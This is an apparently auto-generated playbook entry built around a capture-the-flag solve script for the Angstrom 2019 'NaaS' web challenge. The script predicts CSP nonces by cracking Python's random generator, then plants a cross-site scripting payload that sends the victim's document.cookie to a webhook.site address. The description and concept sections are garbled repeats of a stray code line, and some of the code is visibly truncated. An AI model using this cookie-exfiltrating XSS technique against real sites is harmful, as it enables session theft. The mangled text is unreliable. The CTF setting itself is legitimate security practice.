# NaaS

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6C4AA0BBEC619B44`
> Repository: justcatthefish/ctf-writeups
> Original path: 2019-04-25-Angstrom2019/web/NaaS/solve.py
> Source: https://github.com/justcatthefish/ctf-writeups/blob/a4f88dd9865412f41b1981fa88e5893db01e20cc/2019-04-25-Angstrom2019/web/NaaS/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** 2019 04 25 Angstrom 2019
**Difficulty:** 

## Description

!/usr/bin/python3 print(r, int(binascii.hexlify(b64decode(x)), 16))

## Concept

!/usr/bin/python3 print(r, int(binascii.hexlify(b64decode(x)), 16))

## Objective

Use the documented NaaS script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- NaaS
- web_exploitation
- Python

## Tools

python

## Phases

### analysis: Review the documented script

!/usr/bin/python3 print(r, int(binascii.hexlify(b64decode(x)), 16))

**Expected:** The script's inputs and assumptions match the target.

### exploitation: NaaS

Run the documented NaaS script with challenge-specific values.

```python
#!/usr/bin/python3
import requests
import re
import json 
from base64 import b64decode, b64encode
import binascii
import random
import time

from randcrack import RandCrack

s = requests.Session()

def convert(number):
    return str(b64encode(binascii.unhexlify(hex(number)[2:].zfill(32))), encoding="ascii")

r = random.getrandbits(128)
x = convert(r)
assert r == int(binascii.hexlify(b64decode(x)), 16)

# print(r, int(binascii.hexlify(b64decode(x)), 16))

payload = '''
location='https://webhook.site/4c65fa74-18f4-4676-8eaf-8262779ba9ab/?q='+btoa(document.cookie);
'''

def getNonces():
    rc = RandCrack()
    scripts = ''*(628//4)
    r = s.post('https://naas.2019.chall.actf.co/nonceify', data=scripts)
    r = json.loads(r.text) 

    nonces = re.findall(r'''nonce-([^']+)''', r["csp"])
    nonces = map(lambda x: int(binascii.hexlify(b64decode(x)), 16), nonces)
    for nonce in nonces:
        n = nonce
        try:
            while n > 0:
                rc.submit(n % (1 > 32
        except:
            print("{}, {}".format(nonce, rc.predict_getrandbits(128)))
    scripts = ''
    for i in range(0, 16):
        next_nonce = convert(rc.predict_getrandbits(128))
        scripts += '''{}'''.format(next_nonce, payload)
    r = s.post('https://paste.2019.chall.actf.co', data={"paste":scripts})

    s.post('https://paste.2019.chall.actf.co/report', json={"url":r.url})
    print(r.text, r.url)
    
getNonces()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `justcatthefish/ctf-writeups`
- Path: `2019-04-25-Angstrom2019/web/NaaS/solve.py`
- Commit: `a4f88dd9865412f41b1981fa88e5893db01e20cc`
- URL: https://github.com/justcatthefish/ctf-writeups/blob/a4f88dd9865412f41b1981fa88e5893db01e20cc/2019-04-25-Angstrom2019/web/NaaS/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
